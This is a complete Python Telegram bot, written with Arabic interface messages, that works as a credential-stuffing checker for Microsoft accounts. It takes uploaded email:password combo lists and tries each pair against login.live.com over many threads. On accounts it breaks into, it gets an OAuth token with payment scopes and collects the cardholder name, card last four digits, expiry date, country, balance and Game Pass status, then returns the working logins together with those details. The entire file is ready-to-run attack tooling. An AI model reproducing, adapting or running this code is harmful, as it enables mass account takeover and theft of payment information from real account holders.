# encoding: utf-8
import json
import os
import re
import signal
import sys
import time
import threading
import urllib.parse
from concurrent.futures import ThreadPoolExecutor, as_completed

import requests
import telebot
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

DEFAULT_BOT_TOKEN = ""
BOT_TOKEN = (os.getenv("BOT_TOKEN") or DEFAULT_BOT_TOKEN).strip()
if not BOT_TOKEN:
    raise RuntimeError("يرجى ضبط متغير BOT_TOKEN في بيئة التشغيل (Railway).")

ALLOWED_CHAT_ID_RAW = (os.getenv("ALLOWED_CHAT_ID") or "1288659295").strip()
ALLOWED_CHAT_ID = int(ALLOWED_CHAT_ID_RAW) if ALLOWED_CHAT_ID_RAW.lstrip("-").isdigit() else None

try:
    THREADS = max(2, min(int((os.getenv("THREADS") or "10").strip()), 25))
except ValueError:
    THREADS = 10

TIMEOUT = 7

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
TEMP_DIR = os.path.join(BASE_DIR, "bot_files")
os.makedirs(TEMP_DIR, exist_ok=True)

bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML", threaded=True)

ACTIVE_SCANS = {}
ACTIVE_SCANS_LOCK = threading.Lock()
SCAN_SEQ = 0
SHUTDOWN_EVENT = threading.Event()

USER_AGENT = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/125.0.0.0 Safari/537.36 Edg/125.0.0.0"
)

BASE_COOKIES = {
    "MSPOK": "$uuid-175ae920-bd12-4d7c-ad6d-9b92a6818f89",
    "MSFPC": "GUID=09547181a6984b52ad37278edb4b6ee6&HASH=0954&LV=202405&V=4&LU=1714868413949",
}

ACTIVE_GAMEPASS_KEYWORDS = (
    "game pass ultimate",
    "pc game pass",
    "xbox game pass",
    "game pass",
    "gamepass",
)


def log_msg(tag: str, target: str, info: str) -> None:
    print(f"[{tag}] {target} -> {info}", flush=True)


def is_authorized(chat_id: int) -> bool:
    if ALLOWED_CHAT_ID is None:
        return True
    return chat_id == ALLOWED_CHAT_ID


def is_current_scan(chat_id: int, scan_id: int, cancel_event: threading.Event) -> bool:
    if SHUTDOWN_EVENT.is_set() or cancel_event.is_set():
        return False
    with ACTIVE_SCANS_LOCK:
        entry = ACTIVE_SCANS.get(chat_id)
        return bool(entry and entry.get("scan_id") == scan_id and entry.get("cancel_event") is cancel_event)


def safe_get(data, path, default=None):
    current = data
    for key in path:
        if isinstance(current, dict) and key in current:
            current = current[key]
        elif isinstance(current, list) and isinstance(key, int) and 0 <= key < len(current):
            current = current[key]
        else:
            return default
    return current if current is not None else default


def parse_combos_from_text(content: str):
    combos = []
    seen = set()
    for raw_line in content.splitlines():
        line = raw_line.strip()
        if not line or line.startswith("#") or line.startswith("//") or ":" not in line:
            continue
        username, password = line.split(":", 1)
        username = username.strip()
        password = password.strip()
        if not username or not password:
            continue
        pair = f"{username}:{password}"
        if pair not in seen:
            seen.add(pair)
            combos.append((username, password))
    return combos


def extract_active_subscription_title(trans_source: str) -> str:
    try:
        trans_json = json.loads(trans_source) if trans_source else {}
        transactions = trans_json if isinstance(trans_json, list) else safe_get(trans_json, ["value"], [])
        if isinstance(transactions, list):
            for tx in transactions:
                if not isinstance(tx, dict):
                    continue
                status = str(safe_get(tx, ["status"]) or safe_get(tx, ["state"]) or "").lower()
                title = (
                    safe_get(tx, ["title"])
                    or safe_get(tx, ["productTitle"])
                    or safe_get(tx, ["name"])
                    or ""
                )
                title_str = str(title).strip()
                title_lower = title_str.lower()
                if any(kw in title_lower for kw in ACTIVE_GAMEPASS_KEYWORDS):
                    if any(bad in status for bad in ("cancel", "refund", "failed", "expired", "declined")):
                        continue
                    return title_str
    except Exception as e:
        log_msg("SUB_PARSE", "transactions", str(e))
    return ""


def has_gamepass_subscription(sub_title: str, capture_data: str) -> bool:
    sub_lower = (sub_title or "").strip().lower()
    if sub_lower and sub_lower != "none":
        if any(kw in sub_lower for kw in ACTIVE_GAMEPASS_KEYWORDS):
            return True

    sub_match = re.search(r"\[Sub:\s*([^\|\]]+)\]", capture_data or "", flags=re.IGNORECASE)
    if sub_match:
        parsed_sub = sub_match.group(1).strip().lower()
        if parsed_sub and parsed_sub != "none":
            if any(kw in parsed_sub for kw in ACTIVE_GAMEPASS_KEYWORDS):
                return True

    return False


def parse_all_captures(pay_source: str, trans_source: str):
    try:
        pay_json = json.loads(pay_source) if pay_source else {}
        trans_json = json.loads(trans_source) if trans_source else {}

        instruments = pay_json if isinstance(pay_json, list) else safe_get(pay_json, ["value"], [])
        first_inst = instruments[0] if isinstance(instruments, list) and instruments else {}

        fullname = (
            safe_get(first_inst, ["accountHolderName"])
            or safe_get(first_inst, ["details", "accountHolderName"])
            or "N/A"
        )
        last4 = (
            safe_get(first_inst, ["lastFourDigits"])
            or safe_get(first_inst, ["details", "lastFourDigits"])
            or "N/A"
        )
        card_type = (
            safe_get(first_inst, ["cardType"])
            or safe_get(first_inst, ["paymentMethodFamily"])
            or "N/A"
        )
        exp_m = (
            safe_get(first_inst, ["expiryMonth"])
            or safe_get(first_inst, ["details", "expiryMonth"])
            or "N/A"
        )
        exp_y = (
            safe_get(first_inst, ["expiryYear"])
            or safe_get(first_inst, ["details", "expiryYear"])
            or "N/A"
        )
        country = (
            safe_get(first_inst, ["address", "country"])
            or safe_get(first_inst, ["country"])
            or "N/A"
        )

        transactions = trans_json if isinstance(trans_json, list) else safe_get(trans_json, ["value"], [])
        first_tx = transactions[0] if isinstance(transactions, list) and transactions else {}

        balance = safe_get(first_tx, ["balance"], "0.00")
        currency = safe_get(first_tx, ["currency"]) or safe_get(first_tx, ["totalAmountCurrency"]) or "USD"
        active_sub = extract_active_subscription_title(trans_source)
        subscription = (
            active_sub
            or safe_get(first_tx, ["title"])
            or safe_get(first_tx, ["productTitle"])
            or "None"
        )
        quantity = safe_get(first_tx, ["quantity"], "1")
        price = safe_get(first_tx, ["totalAmount"], "0.00")

        if fullname == "N/A":
            m = re.search(r'"accountHolderName"\s*:\s*"([^"]+)"', pay_source)
            if m:
                fullname = m.group(1)
        if last4 == "N/A":
            m = re.search(r'"lastFourDigits"\s*:\s*"([^"]+)"', pay_source)
            if m:
                last4 = m.group(1)
        if country == "N/A":
            m = re.search(r'"country"\s*:\s*"([^"]+)"', pay_source)
            if m:
                country = m.group(1)

        card_info = f"[CardHolder: {fullname} | CC Last4: {last4} | Exp: {exp_m}/{exp_y} | Type: {card_type}]"
        wallet_info = f"[Balance: {balance} {currency} | Sub: {subscription} | Price: {price} {currency} | Qty: {quantity}]"
        capture_str = f"{wallet_info} | {card_info} | Country: {country}"
        return capture_str, str(subscription)
    except Exception as e:
        log_msg("PARSE_EXC", "capture", str(e))
        return "Parsed with errors", "None"


def check_single_account(username: str, password: str, cancel_event: threading.Event):
    if SHUTDOWN_EVENT.is_set() or cancel_event.is_set():
        return ("CANCELLED", None)

    session = requests.Session()
    session.headers.update({
        "User-Agent": USER_AGENT,
        "Accept-Language": "en-US,en;q=0.9",
    })
    session.cookies.update(BASE_COOKIES)

    us_enc = urllib.parse.quote(username)
    ps_enc = urllib.parse.quote(password)

    post_url = (
        "https://login.live.com/ppsecure/post.srf?client_id=0000000048170EF2&"
        "redirect_uri=https%3A%2F%2Flogin.live.com%2Foauth20_desktop.srf&"
        "response_type=token&scope=service%3A%3Aoutlook.office.com%3A%3AMBI_SSL&"
        "display=touch&username=" + us_enc + "&contextid=2CCDB02DC526CA71&bk=1665024852&"
        "uaid=a5b22c26bc704002ac309462e8d061bb&pid=15216"
    )

    payload = (
        f"ps=2&psRNGCDefaultType=&psRNGCEntropy=&psRNGCSLK=&canary=&ctx=&hpgrequestid=&"
        f"PPFT=-Dim7vMfzjynvFHsYUX3COk7z2NZzCSnDj42yEbbf18uNb%21Gl%21I9kGKmv895GTY7Ilpr2XXnnVtOSLIiqU%21RssMLamTzQEfbiJbXxrOD4nPZ4vTDo8s*CJdw6MoHmVuCcuCyH1kBvpgtCLUcPsDdx09kFqsWFDy9co%21nwbCVhXJ*sjt8rZhAAUbA2nA7Z%21GK5uQ%24%24&"
        f"PPSX=PassportRN&NewUser=1&FoundMSAs=&fspost=0&i21=0&CookieDisclosure=0&IsFidoSupported=1&"
        f"isSignupPost=0&isRecoveryAttemptPost=0&i13=1&login={us_enc}&loginfmt={us_enc}&"
        f"type=11&LoginOptions=1&lrt=&lrtPartition=&hisRegion=&hisScaleUnit=&passwd={ps_enc}"
    )

    headers = {
        "Host": "login.live.com",
        "Connection": "keep-alive",
        "Origin": "https://login.live.com",
        "Content-Type": "application/x-www-form-urlencoded",
        "Content-Length": str(len(payload)),
    }

    try:
        if SHUTDOWN_EVENT.is_set() or cancel_event.is_set():
            return ("CANCELLED", None)

        resp = session.post(
            post_url,
            data=payload,
            headers=headers,
            allow_redirects=True,
            timeout=TIMEOUT,
            verify=False,
        )

        if SHUTDOWN_EVENT.is_set() or cancel_event.is_set():
            return ("CANCELLED", None)

        source = resp.text
        address = resp.url
        cookies_str = str(session.cookies.get_dict())

        if "two-factor" in source.lower() or "2fa" in source.lower() or "security info" in source.lower():
            return ("2FA", None)

        if "account has been locked" in source.lower() or "your account is locked" in source.lower():
            return ("BAD", None)

        bad_markers = (
            "Your account or password is incorrect.",
            "That Microsoft account doesn't exist",
            "Sign in to your Microsoft account",
        )
        if any(err in source for err in bad_markers):
            return ("BAD", None)

        is_success = (
            "ANON" in cookies_str
            or "WLSSC" in cookies_str
            or "https://login.live.com/oauth20_desktop.srf?" in address
        )
        if not is_success:
            return ("BAD", None)

        auth_get_url = (
            "https://login.live.com/oauth20_authorize.srf?"
            "client_id=000000000004773A&response_type=token&"
            "scope=PIFD.Read+PIFD.Create+PIFD.Update+PIFD.Delete&"
            "redirect_uri=https%3A%2F%2Faccount.microsoft.com%2Fauth%2Fcomplete-silent-delegate-auth&"
            "state=%7B%22userId%22%3A%22bf3383c9b44aa8c9%22%2C%22scopeSet%22%3A%22pidl%22%7D&prompt=none"
        )

        auth_resp = session.get(auth_get_url, allow_redirects=True, timeout=TIMEOUT, verify=False)
        if SHUTDOWN_EVENT.is_set() or cancel_event.is_set():
            return ("CANCELLED", None)

        final_address = auth_resp.url

        atk = None
        if "access_token=" in final_address:
            try:
                fragment = final_address.split("access_token=", 1)[1]
                atk = fragment.split("&", 1)[0]
            except Exception:
                atk = None

        if not atk:
            return ("BAD", None)

        pay_headers = {
            "Authorization": f'MSADELEGATE1.0="{atk}"',
            "Accept": "application/json",
            "Content-Type": "application/json",
            "Host": "paymentinstruments.mp.microsoft.com",
            "Origin": "https://account.microsoft.com",
            "Referer": "https://account.microsoft.com/",
        }

        pay_url = "https://paymentinstruments.mp.microsoft.com/v6.0/users/me/paymentInstrumentsEx?status=active,removed&language=en-US"
        trans_url = "https://paymentinstruments.mp.microsoft.com/v6.0/users/me/paymentTransactions"

        pay_resp = session.get(pay_url, headers=pay_headers, timeout=TIMEOUT, verify=False)
        if SHUTDOWN_EVENT.is_set() or cancel_event.is_set():
            return ("CANCELLED", None)

        trans_resp = session.get(trans_url, headers=pay_headers, timeout=TIMEOUT, verify=False)
        if SHUTDOWN_EVENT.is_set() or cancel_event.is_set():
            return ("CANCELLED", None)

        capture_data, sub_title = parse_all_captures(pay_resp.text, trans_resp.text)
        is_gp = has_gamepass_subscription(sub_title, capture_data)
        return ("HIT", {"capture": capture_data, "gamepass": is_gp})

    except Exception as e:
        if SHUTDOWN_EVENT.is_set() or cancel_event.is_set():
            return ("CANCELLED", None)
        log_msg("CHECK_EXC", username, str(e))
        return ("ERROR", None)
    finally:
        session.close()


def send_temp_document(chat_id: int, scan_id: int, cancel_event: threading.Event, filename: str, lines, caption: str) -> None:
    if not lines or not is_current_scan(chat_id, scan_id, cancel_event):
        return
    out_path = os.path.join(TEMP_DIR, filename)
    try:
        with open(out_path, "w", encoding="utf-8") as f:
            f.write("\n".join(lines) + "\n")
        for attempt in range(2):
            if not is_current_scan(chat_id, scan_id, cancel_event):
                return
            try:
                with open(out_path, "rb") as doc:
                    bot.send_document(chat_id, doc, caption=caption)
                break
            except Exception as e:
                log_msg("DOC_SEND_RETRY", filename, f"attempt={attempt + 1} err={e}")
                time.sleep(1)
    except Exception as e:
        log_msg("DOC_SEND", filename, str(e))
    finally:
        if os.path.exists(out_path):
            try:
                os.remove(out_path)
            except Exception:
                pass


def delete_message_safe(chat_id: int, message_id) -> None:
    if message_id is None:
        return
    try:
        bot.delete_message(chat_id, message_id)
    except Exception:
        pass


def send_summary_safe(chat_id: int, text: str) -> None:
    for attempt in range(2):
        try:
            bot.send_message(chat_id, text)
            log_msg("SUMMARY_SENT", str(chat_id), f"attempt={attempt + 1}")
            return
        except Exception as e:
            log_msg("SUMMARY_HTML_EXC", str(chat_id), f"attempt={attempt + 1} err={e}")
            time.sleep(1)
    try:
        plain = re.sub(r"<[^>]+>", "", text)
        bot.send_message(chat_id, plain, parse_mode=None)
        log_msg("SUMMARY_SENT", str(chat_id), "plain_fallback")
    except Exception as e2:
        log_msg("SUMMARY_PLAIN_EXC", str(chat_id), str(e2))


def run_scan_job(chat_id: int, scan_id: int, combos, cancel_event: threading.Event, reply_to_msg_id=None):
    start_ts = time.time()
    total = len(combos)
    log_msg("SCAN_START", f"{chat_id}#{scan_id}", f"total={total}")

    lock = threading.Lock()
    stats = {"hits": 0, "bad": 0, "two_fa": 0, "errors": 0, "checked": 0}
    gamepass_lines = []
    games_only_lines = []
    seen_hits = set()

    done_event = threading.Event()
    status_holder = {"status_msg_id": None, "progress_msg_id": None}

    def send_initial_notices():
        try:
            if is_current_scan(chat_id, scan_id, cancel_event) and reply_to_msg_id is not None:
                s_msg = bot.send_message(
                    chat_id,
                    f"🚀 تم استلام <b>{total}</b> كومبو، جاري الفحص...",
                    reply_to_message_id=reply_to_msg_id,
                )
                if is_current_scan(chat_id, scan_id, cancel_event):
                    status_holder["status_msg_id"] = getattr(s_msg, "message_id", None)
                else:
                    delete_message_safe(chat_id, getattr(s_msg, "message_id", None))
        except Exception as e:
            log_msg("INIT_MSG_EXC", f"{chat_id}#{scan_id}", str(e))

        if total > 15 and not done_event.is_set() and is_current_scan(chat_id, scan_id, cancel_event):
            try:
                p_msg = bot.send_message(
                    chat_id,
                    f"⏳ جاري الفحص: <b>0/{total}</b>\n💎 Hits: 0 | ❌ Bad: 0 | ⚠️ Errors: 0",
                )
                if is_current_scan(chat_id, scan_id, cancel_event):
                    status_holder["progress_msg_id"] = getattr(p_msg, "message_id", None)
                else:
                    delete_message_safe(chat_id, getattr(p_msg, "message_id", None))
            except Exception as e:
                log_msg("PROG_MSG_EXC", f"{chat_id}#{scan_id}", str(e))

    notice_thread = threading.Thread(target=send_initial_notices, daemon=True)
    notice_thread.start()

    def progress_updater():
        while not done_event.wait(8):
            if not is_current_scan(chat_id, scan_id, cancel_event):
                break
            p_id = status_holder["progress_msg_id"]
            if p_id is None:
                continue
            with lock:
                c_now = stats["checked"]
                h_now = stats["hits"]
                b_now = stats["bad"]
                e_now = stats["errors"]
            try:
                if is_current_scan(chat_id, scan_id, cancel_event):
                    bot.edit_message_text(
                        f"⏳ جاري الفحص: <b>{c_now}/{total}</b>\n💎 Hits: {h_now} | ❌ Bad: {b_now} | ⚠️ Errors: {e_now}",
                        chat_id,
                        p_id,
                    )
            except Exception:
                pass

    updater_thread = None
    if total > 15:
        updater_thread = threading.Thread(target=progress_updater, daemon=True)
        updater_thread.start()

    def worker(combo):
        if not is_current_scan(chat_id, scan_id, cancel_event):
            return
        username, password = combo
        status, info = check_single_account(username, password, cancel_event)
        if not is_current_scan(chat_id, scan_id, cancel_event) or status == "CANCELLED":
            return

        if status == "HIT":
            info = info or {}
            capture_data = info.get("capture", "Parsed with errors")
            is_gp = bool(info.get("gamepass", False))
            hit_key = f"{username}:{password}"

            with lock:
                if not is_current_scan(chat_id, scan_id, cancel_event):
                    return
                stats["checked"] += 1
                if hit_key in seen_hits:
                    return
                seen_hits.add(hit_key)
                stats["hits"] += 1
                if is_gp:
                    gamepass_lines.append(f"{username}:{password} | {capture_data} | كيم باص نشط")
                else:
                    games_only_lines.append(f"{username}:{password} | {capture_data} | العاب فقط")
        else:
            with lock:
                if not is_current_scan(chat_id, scan_id, cancel_event):
                    return
                stats["checked"] += 1
                if status == "2FA":
                    stats["two_fa"] += 1
                elif status == "ERROR":
                    stats["errors"] += 1
                else:
                    stats["bad"] += 1

    executor = ThreadPoolExecutor(max_workers=THREADS)
    try:
        futures = [executor.submit(worker, c) for c in combos]
        for fut in as_completed(futures):
            if not is_current_scan(chat_id, scan_id, cancel_event):
                for pending in futures:
                    pending.cancel()
                break
            try:
                fut.result()
            except Exception as e:
                log_msg("FUT_EXC", f"{chat_id}#{scan_id}", str(e))
    except Exception as e:
        log_msg("SCAN_LOOP_EXC", f"{chat_id}#{scan_id}", str(e))
    finally:
        done_event.set()
        try:
            executor.shutdown(wait=False, cancel_futures=True)
        except TypeError:
            executor.shutdown(wait=False)

        notice_thread.join(timeout=1.0)
        if updater_thread is not None:
            updater_thread.join(timeout=1.0)

        delete_message_safe(chat_id, status_holder["progress_msg_id"])
        delete_message_safe(chat_id, status_holder["status_msg_id"])

        with ACTIVE_SCANS_LOCK:
            current = ACTIVE_SCANS.get(chat_id)
            if current and current.get("scan_id") == scan_id:
                ACTIVE_SCANS.pop(chat_id, None)

    elapsed = round(time.time() - start_ts, 2)
    if SHUTDOWN_EVENT.is_set() or cancel_event.is_set() or not is_current_scan(chat_id, scan_id, cancel_event):
        log_msg("SCAN_CANCELLED", f"{chat_id}#{scan_id}", f"Stopped at {stats['checked']}/{total} in {elapsed}s")
        return

    log_msg("SCAN_DONE", f"{chat_id}#{scan_id}", f"checked={stats['checked']}/{total} hits={stats['hits']} elapsed={elapsed}s")

    no_hits_line = "\n🚫 تم فحص الملف، لا يوجد صيد" if stats["hits"] == 0 else ""

    summary = (
        f"🏁 <b>انتهى الفحص</b>{no_hits_line}\n"
        f"━━━━━━━━━━━━━━━━━━━\n"
        f"💎 Hits: {stats['hits']}\n"
        f"🎮 Game Pass: {len(gamepass_lines)}\n"
        f"🕹️ Games Only: {len(games_only_lines)}\n"
        f"❌ Bad: {stats['bad']}\n"
        f"🔒 2FA: {stats['two_fa']}\n"
        f"⚠️ Errors: {stats['errors']}\n"
        f"📊 Total Checks: {stats['checked']}\n"
        f"━━━━━━━━━━━━━━━━━━━\n"
        f"💎 Xbox vip0 | 👤 SALH"
    )
    send_summary_safe(chat_id, summary)

    send_temp_document(
        chat_id,
        scan_id,
        cancel_event,
        f"gamepass_hits_{chat_id}.txt",
        gamepass_lines,
        "Game Pass",
    )
    send_temp_document(
        chat_id,
        scan_id,
        cancel_event,
        f"games_only_hits_{chat_id}.txt",
        games_only_lines,
        "Games Only",
    )


@bot.message_handler(commands=["start"])
def cmd_start(message):
    if not is_authorized(message.chat.id):
        return
    bot.reply_to(
        message,
        "👋 أهلاً بك! أرسل ملف كومبو بصيغة <code>.txt</code> (بصيغة <code>email:password</code>) وسأبدأ فحصه وإرسال ملفات النتائج لك بعد الانتهاء.",
    )


@bot.message_handler(content_types=["document"])
def handle_document(message):
    global SCAN_SEQ
    if not is_authorized(message.chat.id) or SHUTDOWN_EVENT.is_set():
        return

    doc = message.document
    if not doc.file_name or not doc.file_name.lower().endswith(".txt"):
        bot.reply_to(message, "⚠️ يرجى إرسال ملف نصي بصيغة <code>.txt</code> فقط.")
        return

    tmp_path = os.path.join(TEMP_DIR, f"combo_{message.chat.id}_{doc.file_id}.txt")
    try:
        file_info = bot.get_file(doc.file_id)
        downloaded = bot.download_file(file_info.file_path)
        with open(tmp_path, "wb") as f:
            f.write(downloaded)

        with open(tmp_path, "r", encoding="utf-8", errors="ignore") as f:
            combos = parse_combos_from_text(f.read())

        if not combos:
            bot.reply_to(message, "❌ لم أجد أسطر كومبو صالحة بصيغة <code>email:password</code> داخل الملف.")
            return

        new_cancel_event = threading.Event()
        with ACTIVE_SCANS_LOCK:
            SCAN_SEQ += 1
            new_scan_id = SCAN_SEQ
            old_entry = ACTIVE_SCANS.get(message.chat.id)
            if old_entry and old_entry.get("cancel_event"):
                old_entry["cancel_event"].set()

        scan_thread = threading.Thread(
            target=run_scan_job,
            args=(message.chat.id, new_scan_id, combos, new_cancel_event, getattr(message, "message_id", None)),
            daemon=True,
        )

        with ACTIVE_SCANS_LOCK:
            ACTIVE_SCANS[message.chat.id] = {
                "scan_id": new_scan_id,
                "cancel_event": new_cancel_event,
                "thread": scan_thread,
            }

        try:
            scan_thread.start()
        except Exception:
            new_cancel_event.set()
            with ACTIVE_SCANS_LOCK:
                current = ACTIVE_SCANS.get(message.chat.id)
                if current and current.get("scan_id") == new_scan_id:
                    ACTIVE_SCANS.pop(message.chat.id, None)
            raise
    except Exception as e:
        bot.reply_to(message, f"❌ حدث خطأ أثناء استلام الملف: <code>{e}</code>")
    finally:
        if os.path.exists(tmp_path):
            try:
                os.remove(tmp_path)
            except Exception:
                pass


def handle_sigterm(signum, frame):
    log_msg("SIGNAL", "bot", f"Received signal {signum}, shutting down cleanly")
    SHUTDOWN_EVENT.set()
    with ACTIVE_SCANS_LOCK:
        for entry in ACTIVE_SCANS.values():
            if entry.get("cancel_event"):
                entry["cancel_event"].set()
    try:
        bot.stop_polling()
    except Exception:
        pass


if __name__ == "__main__":
    signal.signal(signal.SIGTERM, handle_sigterm)
    signal.signal(signal.SIGINT, handle_sigterm)

    while not SHUTDOWN_EVENT.is_set():
        try:
            bot.infinity_polling(
                skip_pending=False,
                timeout=25,
                long_polling_timeout=20,
                allowed_updates=["message"],
            )
        except Exception as e:
            if SHUTDOWN_EVENT.is_set():
                break
            log_msg("POLLING_EXC", "bot", str(e))
            time.sleep(3)

    sys.exit(0)
